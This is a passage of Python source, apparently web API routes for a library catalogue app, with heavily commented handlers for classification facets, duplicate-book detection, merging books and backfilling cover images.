    restricted copies tells its reader those copies exist. Read off the live
    row, as `Shelving` reads it, so a demotion drops the counts at once.
    """
    if not user.is_admin:
        return ()
    return tuple(
        func.count(Book.id).filter(Collection.access == mark.value)
        for mark in (CollectionAccess.RESERVED, CollectionAccess.RESTRICTED)
    )


def _location(
    name: str, count: int, reserved: int | None = None, restricted: int | None = None
) -> LocationOut:
    return LocationOut(name=name, book_count=count, reserved=reserved, restricted=restricted)


@router.get("/classifications", response_model=ClassificationFacets)
def list_classifications(db: DbSession, current_user: CurrentUser) -> ClassificationFacets:
    """Every heading in the library and every Dewey division, each with a count.

    The source for the classification filter panel, and the counterpart of
    `/tags` and `/locations`. Ordered here so the response is deterministic:
    headings by scheme then number, divisions by number, both ascending, which
    for Dewey is shelf order and for a subject vocabulary is at least stable.
    The order a reader sees is the client's, as it is for tags.

    **The counting is the shelf's**, and this handler deliberately holds none of
    it. A row in `classifications` carries no member, so nothing about it says
    who may see it, and a facet list built here with a bare query would publish
    the subject headings of other people's private reading without returning a
    single Book. `Shelf.classification_facets` applies the viewer's predicate by
    construction, and `tests/test_shelf.py` names this exact disclosure as the
    reason its fourth pass exists.
    """
    headings, divisions = Shelf.seen_by(db, current_user.id).classification_facets()
    return ClassificationFacets(
        headings=sorted(
            (
                HeadingFacetOut(
                    scheme=row.scheme,
                    number=row.number,
                    label=row.label,
                    kind=row.kind,
                    book_count=row.book_count,
                )
                for row in headings
            ),
            key=lambda facet: (facet.scheme, facet.number),
        ),
        divisions=sorted(
            (
                DivisionFacetOut(
                    division=row.division,
                    # This library's own word, not Dewey's caption. The schema
                    # field says why at length.
                    label=ddc.DIVISION_TAGS.get(row.division),
                    book_count=row.book_count,
                )
                for row in divisions
            ),
            key=lambda facet: facet.division,
        ),
    )


# ── Duplicates and merging ────────────────────────────────────────────────────
#
# "Is this the same **book**", which is a different question from "is this the
# same **person**" above: these share `authors.author_key` as a normalisation
# and nothing else, and nothing here reads or writes `author_aliases`. Author
# identity is `authorship.py`'s.


class _DuplicateRow(NamedTuple):
    """One catalogue row as this route reads it, and the whole of what it reads.

    Four columns for the grouping (`id`, `title`, `author`, `instance_id`),
    five more for the card, and the adder, for whether the card may offer the
    row as a merge's loser. Nothing here is an ORM `Book`, and that is the
    point rather than tidiness: once no entity survives the scan, no attribute
    read downstream can lazily load a relationship and quietly re-widen the
    query into the per book N+1 this route has already paid for once.
    """

    id: int
    title: str
    author: str | None
    instance_id: int
    format: BookFormat | None
    publisher: str | None
    year: int | None
    isbn: str | None
    cover_url: str | None
    added_by_user_id: int | None


@router.get("/duplicates", response_model=DuplicateReport)
def list_duplicates(db: DbSession, current_user: CurrentUser) -> DuplicateReport:
    """Books that look like the same work under different ids.

    Matched on normalised title plus author, NOT on ISBN. An accidental exact
    repeat is already refused at the add door, so the case left
    to catch is the one it cannot see: a hardback and a paperback are the same
    book and two legitimately different ISBNs.

    **A deliberate copy is not a duplicate, and this is where the two are told
    apart.** Two paperbacks of one title are two items of one instance
    and would otherwise be the strongest match this endpoint can produce: same
    title, same author, same everything. Offering them for merge would invite
    somebody to destroy a book they own, so each instance is collapsed to one row
    before the grouping runs. What survives is what the collapse could not
    explain, which is exactly the accidental case.

    Grouping happens in Python rather than SQL because the normalisation
    (casefold, strip punctuation, drop a leading article) is not something
    SQLite can express, and the catalogue is small enough that scanning it is
    cheaper than maintaining a normalised column.

    **The scan is unpaginated and the answer is capped, which are two
    different statements.** Every request reads one row per visible Book,
    because a page of the catalogue cannot be grouped on its own: a pair split
    across two pages is two singletons. What the cap cuts is the finished
    grouping, never the population it ran over, so a group is never split by
    it and the answer never depends on a grouping computed in an earlier
    request. The work is unbounded; the answer is not.
    """
    # One statement over `books`, whatever the shelf holds, pinned by
    # `test_books_duplicates.py::TestTheScanCostsOneStatement`. The route used
    # to hydrate the whole visible shelf and then put every duplicate in it
    # through `books_to_out`, for a row the card reads seven fields of.
    #
    # The cost is stated once, in `books_to_out`'s docstring, where a test reads
    # it back and measures against it; a copy here would go stale with nothing
    # failing.
    #
    # `Shelf.select` rather than a bare query, and not as a formality: it
    # rebuilds from `seen_by`'s own criteria tuple, so this projection and the
    # entity read it replaced are narrowed by the same object and cannot
    # diverge. `recognition.Index.build` scans on the same predicate the same
    # way.
    #
    # **A record set's Book is left out**, as `recognition.Index` leaves it:
    # the merge refuses it (`folding.ASetBook`), so a group standing on one
    # would offer a keep that folds nothing, and the vendor's ebook sharing a
    # title with the library's paperback is two books, not an accident.
    rows = [
        _DuplicateRow(*row)
        for row in cast(
            "list[tuple[int, str, str | None, int, BookFormat | None, "
            "str | None, int | None, str | None, str | None, int | None]]",
            Shelf.seen_by(db, current_user.id)
            .where(Book.record_set_id.is_(None))
            .select(
                Book.id,
                Book.title,
                Book.author,
                Book.instance_id,
                Book.format,
                Book.publisher,
                Book.year,
                Book.isbn,
                Book.cover_url,
                Book.added_by_user_id,
            )
            .all(),
        )
    ]

    groups: dict[str, list[_DuplicateRow]] = {}
    for row in _one_per_instance(rows):
        groups.setdefault(_duplicate_key(row), []).append(row)

    # **`len(members) > 1` counts visible rows and is the whole privacy rule of
    # this feature.** `key` is readable plaintext of the title and the author,
    # so a group standing on one visible row plus a sibling the viewer cannot
    # see would publish that sibling's title. Nothing the viewer cannot see is
    # in `rows` at all, so such a group cannot arise here; `DuplicateGroup`
    # refuses to be constructed with one if it ever does.
    #
    # **A group the viewer can neither merge nor relink is left out, and out of
    # the total.** Its card would offer no keep that folds anything and no
    # copy to move, because `merge_books` and `relink_copy` refuse every row
    # in it; yet it would spend the budget, so another member's duplicates
    # sorting first could fill the page and hide every group the viewer can
    # work on, and the capped line would promise groups that working never
    # brings. Whether a group can be worked is read off the rows the card
    # renders, since those are the only ones a keep or a move can send. A row
    # the viewer may merge away is one they may relink, so `may_relink` alone
    # decides; a group whose only row of theirs is out on loan is worked by
    # the move.
    #
    # **So the cap keeps the rows the viewer may merge away first.** Cut in id
    # order, a group over the cap whose first rows were all other members' or
    # out on loan would be left out although the viewer could merge it. The
    # kept rows go back into id order so the card's order does not depend on
    # whose rows they are.
    #
    # **A copy out on loan is never offered as a loser** (owner, Q229): the
    # card leaves a row out of the merge it sends unless `may_merge_away`, so
    # a lent copy counted mergeable there would refuse the whole merge with
    # `COPY_ON_LOAN`, and a group with two lent copies could never fold a third
    # from the page. One `Loans.open_on` over every grouped row, which reads
    # `loans` and leaves the scan's one statement over `books` alone.
    paired = {key: members for key, members in sorted(groups.items()) if len(members) > 1}
    out = frozenset(Loans.open_on(db, [row.id for members in paired.values() for row in members]))
    duplicated = [
        (
            key,
            [_duplicate_member(row, current_user, out) for row in _rendered(members, current_user, out)],
            len(members),
        )
        for key, members in paired.items()
    ]
    workable = [group for group in duplicated if any(member.may_relink for member in group[1])]

    shown: list[DuplicateGroup] = []
    remaining = DUPLICATE_BOOKS_SHOWN
    for key, members_shown, size in workable:
        # Whole groups only. The merge action sends no id the card does not
        # render, so a group cut by the budget would be a merge offered over a
        # subset nobody chose. A group contributes at most `MERGE_BOOKS_MAX`,
        # which is below the budget, so the first group always fits and the
        # answer can stop below the budget but never above it.
        if len(members_shown) > remaining:
            break
        remaining -= len(members_shown)
        shown.append(DuplicateGroup(key=key, size=size, books=members_shown))

    return DuplicateReport(groups=shown, total_groups=len(workable))


def _rendered(members: list[_DuplicateRow], viewer: User, out: frozenset[int]) -> list[_DuplicateRow]:
    """The rows of one group the card renders, in id order: at most
    `MERGE_BOOKS_MAX`, chosen from the rows the viewer may merge away first.

    `sorted` is stable, so between two reads of the same shelf the cut falls
    on the same rows.
    """
    mergeable_first = sorted(members, key=lambda row: not _may_merge_away(row, viewer, out))
    return sorted(mergeable_first[:MERGE_BOOKS_MAX], key=lambda row: row.id)


def _may_merge_away(row: _DuplicateRow, viewer: User, out: frozenset[int]) -> bool:
    """Whether `merge_books` would take the row as a loser: the viewer added
    it or administers, and it is not among `out`, the copies on loan."""
    return owns_or_administers(row.added_by_user_id, viewer) and row.id not in out


def _duplicate_member(row: _DuplicateRow, viewer: User, out: frozenset[int]) -> DuplicateMember:
    """The card's view of one row. `author`, `instance_id` and the adder stay
    behind.

    The author is the half of the key the group already carries, and the
    instance is a fact about another member's copies. The adder and the loan
    are answered as the two things the card needs of them, whether
    `merge_books` would take the row as a loser and whether `relink_copy`
    would move it, so neither rule is spelled a second time in the client;
    `on_loan` says which of the merge's two refusals it is.
    """
    return DuplicateMember(
        id=row.id,
        title=row.title,
        format=row.format,
        publisher=row.publisher,
        year=row.year,
        isbn=row.isbn,
        cover_url=row.cover_url,
        may_merge_away=_may_merge_away(row, viewer, out),
        may_relink=owns_or_administers(row.added_by_user_id, viewer),
        on_loan=row.id in out,
    )


def _one_per_instance(rows: list[_DuplicateRow]) -> list[_DuplicateRow]:
    """One row per instance: its copies are deliberate, never duplicates.

    The representative is the lowest id the viewer sees of it, which is stable
    between two reads of the same shelf. Nothing else depends on which one it
    is: an instance that survives the collapse alone is dropped from the
    result, and one that lands beside a genuine duplicate is being offered as a
    book, not as a copy.

    The id order it leaves behind is the order the member cap cuts at, first
    among the rows the viewer may merge away and then among the rest, so which
    members a group over the cap shows is stable between two reads.
    """
    seen: set[int] = set()
    kept: list[_DuplicateRow] = []
    for row in sorted(rows, key=lambda candidate: candidate.id):
        if row.instance_id not in seen:
            seen.add(row.instance_id)
            kept.append(row)
    return kept


def _duplicate_key(row: _DuplicateRow) -> str:
    """Normalise a book to something two editions of it will share.

    `identity.work_key` is the implementation, and it is there rather than here
    because the MARC importer matches on the same predicate: a wrong answer
    costs a reading status on the wrong edition at the loosest site and merges
    two different books at this one, so which sites share a predicate is that
    module's subject rather than this route's.
    """
    return identity.work_key(row.title, row.author)


@router.post("/merge", response_model=BookOut)
@refuses(403, 404)
def merge_books(
    payload: MergeRequest,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Fold several catalogue entries into one.

    The survivor absorbs anything the others have and it lacks, such as a
    cover or a page count. It never overwrites a value of its own copy, on the
    same principle as enrichment, since the kept row is the one a person chose.
    The description its instance shares, the ISBN included, is the widest
    audience's, as `folding` says: a gap fills only from the same or a wider
    audience, and a private loser's ISBN the survivor does not take is kept as
    a private note for its adder.

    Tags, notes, quotes, highlights, loans and reading statuses are repointed rather than
    dropped. A status collision (both rows read by the same person) keeps the
    one on the survivor, because deleting somebody's reading history to
    satisfy a unique index is not an acceptable way to resolve it.

    A merge deletes its losers, so each one must be a Book the caller added,
    unless the caller is an admin; one that is not refuses the whole merge
    with 409, before anything moves. The survivor may be anybody's: it loses
    nothing, since it never overwrites a value it holds.

    **A copy out on loan is never merged away** (owner, Q229): a loser that is
    out refuses the merge with 409 `code: copy_on_loan`, before anything moves,
    and so does one lent while the merge was under way. The survivor may be
    out, so the lent copy is the one to keep. No merge therefore carries an
    open loan, so none files a lent copy on a restricted shelf.
    An unfiled survivor is never filed on a restricted shelf by a loser.

    A survivor that would be claimed twice, put aside for two live pickups or
    for one while on loan, is refused with 409 carrying `code: held_twice`, and
    nothing is merged.

    **A vendor's licensed ebook, a record set's Book, is never merged**, as
    keeper or loser: 409 carrying `code: record_set_book`, and nothing moves.
    """
    keeper, losers = _merge_parties(payload, db, current_user)
    loser_ids = [loser.id for loser in losers]

    # Absorbing the columns and moving every child row is `folding.fold`, which
    # is also where the flushes and the accession release ordering live. What
    # stays here is this transaction's own business: the covers on disk and
    # when the commit happens.
    #
    # **A writer holding a loser can deadlock with the merge**, which holds
    # every Book it touches in one lock order, and Postgres then aborts one of
    # the two; and another merge can delete one of those Books while this one
    # waits for it, which `fold` raises as `MetAnotherChange`. Either way the
    # merge has written nothing: every write is before this commit, a cover
    # file written for the keeper goes with a rollback, and a losing one is
    # unlinked only after it.
    with (
        _a_set_book_answers_409(),
        a_lost_race_answers_409(db, _MET_ANOTHER_CHANGE),
        _held_twice_answers_409(db),
        _a_loser_lent_meanwhile_answers_409(db, loser_ids),
    ):
        losing = folding.fold(db, keeper, losers)

        _carry_the_cover(db, keeper, losing)
        for loser in losers:
            # Expire before deleting. The repointing above moved rows out from
            # under the loser, but its loaded relationship collections still
            # list them, and the delete cascade walks those collections rather
            # than the database. Without this, every note, quote, loan and
            # status just moved to the keeper is deleted along with the row
            # they came from.
            db.expire(loser)
            db.delete(loser)

        db.commit()

    db.refresh(keeper)
    return book_to_out(keeper, current_user, db)


#: The `code` on the 409 refusing a relink that would show a private title's
#: description to somebody new (`folding.WidensTheDescription`).
PRIVATE_TITLE: Final = "private_title"


#: The 409 for a relink that met a merge or a deadlock, writing nothing.
_MET_ANOTHER_RELINK = "Another change to the same books met this move, and nothing moved. Move it again."


@contextmanager
def _a_private_title_answers_409() -> Iterator[None]:
    """Answer `folding.WidensTheDescription` with 409 `PRIVATE_TITLE`.

    Nothing to roll back: `relink` raises it before its first write.
    """
    try:
        yield
    except folding.WidensTheDescription as refused:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "That title is private, and this copy would show it to somebody new.",
                "code": PRIVATE_TITLE,
            },
        ) from refused


def _merge_parties(payload: MergeRequest, db: Session, current_user: User) -> tuple[Book, list[Book]]:
    """The keeper and the losers of one merge, or the refusal that stops it before anything moves."""
    if payload.keep_id not in payload.book_ids:
        raise HTTPException(status_code=400, detail="keep_id must be one of book_ids")

    books = Shelf.seen_by(db, current_user.id).where(Book.id.in_(payload.book_ids)).all()
    found = {book.id: book for book in books}
    if payload.keep_id not in found:
        raise HTTPException(status_code=404, detail="Book not found")
    if len(found) < 2:
        raise HTTPException(status_code=400, detail="Nothing to merge into that book")

    keeper = found[payload.keep_id]
    losers = [book for book in books if book.id != keeper.id]

    # Seeing a public Book is not enough to delete it. Without this a member
    # could restore another member's trashed Book, fold it into one of their
    # own, which carries off its owner's reading status, notes and quotes, and
    # then purge their own. The rule is `book_for_owner`'s, not
    # `_purgeable_by`'s: an admin may fold away any loser. That is not harmless
    # to the loser's adder. The fold carries their rows onto the survivor, whose
    # own adder may then trash and purge it with those rows, so an admin's
    # merge into a Book the admin added hands the admin that purge. The owner
    # accepted this: an admin is trusted with every member's Books.
    if not all(owns_or_administers(loser.added_by_user_id, current_user) for loser in losers):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail="Only the member who added a book, or an admin, may merge it into another.",
        )
    # A loser that is out is refused (owner, Q229), as withdrawing it is; the
    # keeper may be out. Without it a lent loser's loan lands on another copy,
    # and two lent copies break `uq_loans_one_open_per_book` at the flush
    # (`folding._carry_loans`). It also keeps an open loan off a keeper on a
    # restricted shelf, which is never out itself, so the merge needs no
    # `_refuse_filing_a_loan_restricted`.
    _refuse_a_copy_on_loan(db, losers, _MERGING_A_COPY_ON_LOAN)
    # A merge folds a loser off its shelf into the keeper on the keeper's, so one
    # onto a marked shelf, or off an approval one, is an admin's, as a refile is.
    for copy in losers:
        _refuse_marked_filing(db, keeper.collection_id, [copy], current_user)
    _refuse_the_shelf_the_keeper_takes(db, keeper, losers, current_user)
    return keeper, losers


def _refuse_the_shelf_the_keeper_takes(
    db: Session, keeper: Book, losers: list[Book], current_user: User
) -> None:
    """Refuse a merge filing an unfiled keeper on a loser's marked shelf, as a refile is refused.

    `folding._fill_from` gives an unfiled keeper the first loser's shelf that
    is not restricted. A member is never shown a restricted copy, so for a
    member that is the first loser's shelf: without this a member files a copy
    onto a reserved or reading room shelf by merging (owner, Q266 of ticket 824).
    """
    taken = next((loser.collection_id for loser in losers if loser.collection_id is not None), None)
    if keeper.collection_id is None and taken is not None:
        _refuse_marked_filing(db, taken, [keeper], current_user)


#: The 409 for a merge Postgres aborted to break a deadlock, or one that found
#: a Book another merge deleted.
_MET_ANOTHER_CHANGE = (
    "Another change to the same books met this merge, and nothing was merged. Merge them again."
)

#: The 409's message for a merge that would fold away a copy that is out.
_MERGING_A_COPY_ON_LOAN = "A copy on loan is returned before it is merged into another. Keep it instead."


@contextmanager
def _a_loser_lent_meanwhile_answers_409(db: Session, loser_ids: list[int]) -> Iterator[None]:
    """Answer the merge's `COPY_ON_LOAN` 409 for a loser lent after its refusal.

    `_merge_parties` reads the loans before `folding.fold` holds any Book, and
    that hold does not stop a loan being inserted (`hold_book_ceilings`). A
    loser lent in between, onto a keeper that is out, fails
    `uq_loans_one_open_per_book` at the fold's flush: without this a 500 where
    the route documents a 409. Told from any other integrity error by reading
    the loans again after the rollback, so no engine's constraint wording is
    parsed. With the keeper not out, the loan moves onto it and nothing fails.
    """
    try:
        yield
    except IntegrityError as error:
        db.rollback()
        if Loans.open_on(db, loser_ids):
            raise _a_copy_on_loan(_MERGING_A_COPY_ON_LOAN) from error
        raise


#: The `detail.code` on the 409 a merge answers when the survivor would be
#: claimed twice: put aside for two live pickups, or for one while on loan
#: (`folding.HeldTwice`). The message names neither borrower nor title.
HELD_TWICE: Final = "held_twice"


@contextlib.contextmanager
def _held_twice_answers_409(db: Session) -> Iterator[None]:
    """Answer 409 `HELD_TWICE` where the fold refuses a copy claimed twice, writing nothing."""
    try:
        yield
    except folding.HeldTwice as error:
        db.rollback()
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "Two borrowers claim these copies. Cancel a pickup or return the loan first.",
                "code": HELD_TWICE,
            },
        ) from error


def _carry_the_cover(db: Session, keeper: Book, losing: frozenset[int]) -> None:
    """Put the cover the fold chose under the keeper's instance, before the commit.

    `folding` gives the keeper's instance the winning description, the cover
    included, so a held cover's URL may name a losing instance's file, which
    goes with that instance when the commit sweeps it
    (`models._its_cover_goes_with_it`). The bytes are written under the
    keeper's instance here, a write and not a move: a write before the commit
    is undone by `settle` and `write_over` on a rollback, where a move would
    leave the losing instance's row naming a file that left it. Versioned,
    because the keeper's name may already be in a browser's cache.

    **Only a file of an instance this merge takes is carried.** A held URL is
    stored under an instance id, so one naming any other instance would copy
    a cover the caller may not see; it is cleared instead.

    **The keeper's own held cover is versioned again** when the merge takes an
    instance: a copy of the losing instance moves onto the keeper's, and the URL
    it shows names the copy (Q225), so without a new version a browser holding
    that URL keeps showing the losing cover for a week.

    A write that fails clears the cover rather than failing the merge, which
    is what the move it replaces did; the losing file is then swept, and an
    uploaded cover is lost with it, logged.
    """
    source = covers.held_by(keeper.cover_url)
    if source is None or not losing:
        return
    if source == keeper.instance_id:
        keeper.cover_url = covers.replaced_url(source, _held_extension(keeper.cover_url))
        return
    if source not in losing:
        logger.warning(
            "A merge's cover named instance %d, which it does not take; cleared",
            source,
            extra=logs.event("merge_cover.cleared", instance_id=source),
        )
        keeper.cover_url = None
        return
    data = cover_store.cover_bytes(source)
    try:
        if data is None:
            raise FileNotFoundError(f"no file for instance {source}")
        before = cover_store.on_disk(keeper.instance_id)
        destination = cover_store.write_over(db, keeper.instance_id, data)
    except OSError as error:
        logger.warning(
            "Could not carry the cover of instance %d in a merge: %s",
            source,
            error,
            extra=logs.event("merge_cover.not_carried", instance_id=source, error=type(error).__name__),
        )
        keeper.cover_url = None
        return
    keeper.cover_url = covers.replaced_url(keeper.instance_id, destination.suffix.lstrip("."))
    covers.settle(db, keeper.instance_id, keeper.cover_url, before)


def _held_extension(url: str | None) -> str:
    """The extension a held cover's URL names, without its version."""
    return (covers.unversioned(url) or "").rpartition(".")[2]


# ── Covers ────────────────────────────────────────────────────────────────────

#: Books one backfill run repairs.
#:
#: **Bounded because it holds an HTTP request open while it fetches**, and it is
#: what a press examines at most rather than what a run costs:
#: `COVER_BACKFILL_DEADLINE_SECONDS` bounds the run's life whatever the hundred is.
#: The response says how many are left, and the caller presses again.
MAX_BACKFILL_BOOKS: Final = 100

#: Wall clock one book of a backfill run may spend.
#:
#: **Twelve, two hops of `covers.TIMEOUT_SECONDS`.** One cover book is a candidate
#: check and then a download, each of which may walk up to `covers.MAX_REDIRECTS`
#: further hops, and with no budget every one of those hops gets the full
#: `covers.TIMEOUT_SECONDS`: `covers.resolve_and_store` records what that bounds
#: and what it does not. Passing this is what makes a book's cost a number, and so
#: what makes a wave's.
#:
#: **A book that runs out of budget is not lost and is not skipped.** Past it the
#: best candidate is kept unverified, so the row carries the remote URL and the run
#: counts the book `unreachable`; no file lands behind its id, so it is a candidate
#: again on the next pass through the library. That is the trade
#: `covers.INTERACTIVE_BUDGET_SECONDS` makes on the add path, for a caller who is
#: waiting on one book rather than on a run of them.
#:
#: **Not that constant's four.** Four is sized against a person watching one book
#: being added, and Open Library answers every cover with a chain of three hops
#: (`covers.COVER_HOSTS` measured it), so four here would report `unreachable` for
#: covers that are merely behind two redirects.
#:
#: **Retuning `covers.TIMEOUT_SECONDS` means retuning this.** A budget that is not
#: whole hops of it buys a fraction of a hop nothing can spend, `_hop_seconds`
#: giving a hop the smaller of that timeout and what is left, so
#: `test_a_books_budget_is_whole_hops` goes red on the hop timeout moving and the
#: edit it is asking for is here rather than there.
COVER_BACKFILL_BUDGET_SECONDS: Final = 12

#: How long one backfill run may spend waiting for fetch slots.
#:
#: **Twenty four, and this route's first deadline of any kind.** Without one a run
#: was bounded only by the batch: `ceil(MAX_BACKFILL_BOOKS /
#: covers.MAX_CONCURRENT_FETCHES)` waves, 17, of whatever one book cost, which with
#: nothing bounding a book was the figure `covers.INTERACTIVE_BUDGET_SECONDS`
#: derives for an unbudgeted walk and put a run near 400s. At
#: `ratelimit.COVER_BACKFILL_LIMIT`'s 0.1 presses a second that is **41 runs in
#: flight from one member**, each holding a connection and six fetch slots, which
#: is what this constant and `covers.FETCHES_AT_ONCE` close between them.
#:
#: * **The hold.** `get_current_user` checks a connection out before this runs and
#:   `get_db` returns it only after the response, so a run holds one for its whole
#:   life: this plus one `COVER_BACKFILL_BUDGET_SECONDS`, because the check before a
#:   wave is `left(ends) <= 0`, so a wave admitted just under 24 runs a full book
#:   after it. `0.1 x 36s` is **3.6 runs in flight**, against 41.
#:
#:   **One budget and not one per book of the wave, and what makes that true is
#:   where the wave's cancels sit.** The handler cancels every unstarted
#:   submission of a wave before it reads any of them; interleaved, a worker freed
#:   during one read starts the next offset and the wave drains serially for a
#:   budget a book, measured at 0.919s against a claimed 0.400s. The comment at
#:   that loop carries the measurement, and this figure is only the hold while the
#:   ordering there holds.
#: * **The sibling's hold is the ceiling, not a number repeated here.**
#:   `IDENTIFIER_BACKFILL_DEADLINE_SECONDS` argues its own hold down to a share of
#:   the pool and states the pool's size; this route's arrival rate is the same, so
#:   the comparison is between the two holds and
#:   `TestTheDeadlineIsDerivedRatherThanChosen` asserts it rather than copying the
#:   figure a third time.
#: * **The wave.** Two whole `COVER_BACKFILL_BUDGET_SECONDS`, so where every book
#:   spends its whole budget a cut lands where a wave would have ended rather than
#:   mid wave.
#:
#: **It does not make this route safe for the pool**, for the reason the sibling
#: constant states in full: the limiter keys on a username and under
#: `AUTH_MODE=proxy` a username is free, so no arrival rate bounds the adversarial
#: case. It moves one member's hold and removes no class.
#:
#: **This figure exists because the fan out runs inside the request.** Move it to a
#: background job and this is deleted rather than retuned, while
#: `covers.FETCHES_AT_ONCE`, the per book budget and the cursor all survive
#: unchanged.
COVER_BACKFILL_DEADLINE_SECONDS: Final = 24

#: The three outcomes `CoverBackfillOut` counts, as the run's own walk labels one
#: book.
#:
#: A `Literal` for `_Bucket`'s reason, which that alias states: the counts are taken
#: with `list.count`, so a typo in one of the three reports 0 for that outcome while
#: `examined`, which is the length of the run rather than their sum, stays right.
#: Nothing on the wire would say so. Against this alias mypy refuses the typo.
_Cover = Literal["stored", "unreachable", "still_missing"]


@router.post("/covers/backfill", response_model=CoverBackfillOut)
def backfill_covers(
    db: DbSession,
    current_user: CurrentUser,
    after_id: Annotated[
        int,
        Query(
            ge=0,
            # Bounded above as well as below, and the upper bound is not
            # decoration. A Python int has no ceiling and SQLite's does, so
            # without this a bigint passes validation, reaches the driver and
            # raises `OverflowError` from inside the query: a 500 out of the
            # unhandled-exception handler, which classes a bad request as a bug
            # in our own code. Every other numeric query parameter here is
            # bounded at both ends for the same reason.
            le=MAX_ROW_ID,
            description="Carry on past this book id. From the previous reply.",
        ),
    ] = 0,
) -> CoverBackfillOut:
    """Fetch and store the covers of books that are missing one.

    This is what repairs a library that already exists. Storing covers on the
    way in only helps books added afterwards, and the books that need it most
    are the thousands that arrived through a CSV import, which never resolved a
    cover at all.

    **Scoped to the books the caller can see**, like every other query here. An
    admin-only backfill would be worse, not better: `visible_to` has no admin
    bypass, so an admin running it could never repair another member's private
    books, and those books would have no way to be repaired at all. Each member
    repairs their own shelf instead, and the privacy rule is not bent to make an
    operator action work.

    Targets every book with **no cover file behind its id**, which is the set
    that needs one: a book that never had a cover, a book whose `cover_url`
    points at a third party (that is what rots, a file on this volume is not),
    and a book whose column claims a local cover the directory does not have.
    The last case is why this reads the directory rather than the column: they
    can drift, files being the one thing a database row does not carry with it.

    **`after_id` is a cursor, and it is what lets this finish.** Without it the
    batch is the first hundred candidates by id, and a book that cannot be fixed
    stays a candidate, so it sits at the front of every subsequent run for ever.
    Measured across ten ISBNs, only eight resolved to an image, so roughly a
    fifth of any batch is permanently unfixable and accumulates; a pod with no
    egress produces the same shape on the first run. With the cursor each run
    starts past what the last one tried, and `next_after_id` comes back as 0
    once the end is reached, so pressing again starts over and re-tries the ones
    that failed, which may since have become fixable.

    **Bounded in wall clock as well as in books**, so a slow or blackholing image
    service leaves the batch short rather than holding the request open. A short
    run answers with whatever resolved, counts only the books it has an outcome
    for, and moves the cursor over exactly those, so pressing again resumes at the
    first book this one did not reach. The reply does not distinguish a short run
    from a complete one and does not need to: press again while `remaining` is
    above zero.

    **Each book is bounded too.** A cover is a candidate check and then a
    download, each of which may follow redirects, and with no budget every hop of
    both got a timeout of its own, so one unlucky book could spend what the whole
    run was meant to. Past its budget a book keeps the remote URL, is counted
    `unreachable`, and is a candidate again on the next pass through the library.

    Idempotent either way: a book with a file behind it is never a candidate, so
    a second pass over the same range examines nothing it fixed.
    """
    cover_backfill_limiter.check(current_user.username)

    # One directory read for the whole library, rather than a `stat` per book.
    # A book "has a cover here" when there is a file behind its instance's id,
    # not when its `cover_url` says so: trusting the column is what would let
    # the database and the directory drift apart quietly, and it is also what
    # would stop this being safe to run twice. **One item per instance**: two
    # items of one instance in a wave would write the one file twice.
    on_disk = cover_store.instance_ids()
    catalogue = Shelf.seen_by(db, current_user.id).where(Book.id > after_id).all(Book.id.asc())
    candidates = _one_item_per_instance(book for book in catalogue if book.instance_id not in on_disk)
    batch = candidates[:MAX_BACKFILL_BOOKS]

    ends = deadline.in_(COVER_BACKFILL_DEADLINE_SECONDS)
    outcomes, cut_short = _walk_cover_waves(db, batch, ends)

    db.commit()

    # The unbroken examined run, which is the only thing the cursor may clear.
    #
    # **A book past the cut whose fetch did answer is still stored**, because the
    # bytes are already on this volume: the row is updated and committed above,
    # which is what keeps the column and the directory agreeing. It is counted in
    # no outcome, so the reply understates what this run did and never overstates
    # it, and that book is not a candidate for the next press.
    cleared = outcomes[
        : next(
            (offset for offset, outcome in enumerate(outcomes) if outcome is None),
            len(outcomes),
        )
    ]
    examined = len(cleared)
    stored = cleared.count("stored")
    unreachable = cleared.count("unreachable")
    still_missing = cleared.count("still_missing")
    remaining = len(candidates) - examined
    logger.info(
        "Cover backfill: examined %d of %d, stored %d, unreachable %d, "
        "none found for %d, %d left%s. Totals: %s",
        examined,
        len(batch),
        stored,
        unreachable,
        still_missing,
        remaining,
        ", cut short by the deadline" if cut_short else "",
        covers.outcome_counts(),
        extra=logs.event(
            "cover_backfill.completed",
            examined=examined,
            of=len(batch),
            stored=stored,
            unreachable=unreachable,
            still_missing=still_missing,
            remaining=remaining,
            cut_short=cut_short,
        ),
    )
    return CoverBackfillOut(
        examined=examined,
        stored=stored,
        unreachable=unreachable,
        still_missing=still_missing,
        remaining=remaining,
        # **The last book of the unbroken examined run, never the last book of the
        # batch**, which would skip every book a cut dropped for a whole pass of
        # the library. Where the run examined none of them it is `after_id`
        # unchanged, so the next press resumes where this one stood. 0 at the end,
        # so the next press starts over rather than answering nothing for ever,
        # and a cut can never report the end: a cut means at least one book of the
        # batch has no outcome, so `examined <= len(batch) - 1` and `remaining` is
        # at least 1.
        next_after_id=((batch[examined - 1].id if examined else after_id) if remaining > 0 else 0),
    )


def _one_item_per_instance(books: Iterable[Book]) -> list[Book]:
    """The first of `books` for each instance, in order: the cover is the instance's."""
    seen: set[int] = set()
    kept: list[Book] = []
    for book in books:
        if book.instance_id not in seen:
            seen.add(book.instance_id)
            kept.append(book)
    return kept


def _record_cover(db: Session, book: Book, url: str | None) -> _Cover:
    """Fold one cover backfill answer into its Book, and name the outcome it counts as."""
    if url is None:
        return "still_missing"
    # **The guard is not about the UPDATE, which the unit of work already
    # elides**: an assignment of an equal value emits no statement and this
    # table has no `onupdate`, measured with a cursor listener. What it keeps
    # out is `Book._store_covers_over_https`, which **drops** a value it finds
    # unrenderable rather than passing it through. `resolve_and_store` answers
    # with `supplied` when the download fails, so an unrenderable URL that
    # `backup.restore` wrote through Core, where `@validates` does not fire,
    # comes back here equal to the column: assigning it would null the only
    # cover that row has and log a warning, on a run that repaired nothing.
    # `test_a_run_that_re_resolves_an_unrenderable_stored_cover_keeps_it` fails
    # if this goes.
    if url != book.cover_url:
        book.cover_url = url
    if covers.is_local(url):
        # Empty, because that is `backfill_covers`' `on_disk` as of the
        # candidate read: no file under this id is what made the book a
        # candidate. A commit that fails takes the file with it. Read here,
        # the disk would already hold this run's write; read at submission,
        # it would still leave the download between it and the write. So
        # another request's write since the candidate read stays the
        # concurrency `cover_store.settle` lets through, wherever `before`
        # is taken.
        covers.settle(db, book.instance_id, url, frozenset())
        return "stored"
    # Resolved to a remote URL this server could not download. Counted
    # separately from "no image service has one": with no egress every book
    # lands here, and folding it into either of the other two would report a
    # clean no-op in exactly the situation this exists for.
    return "unreachable"


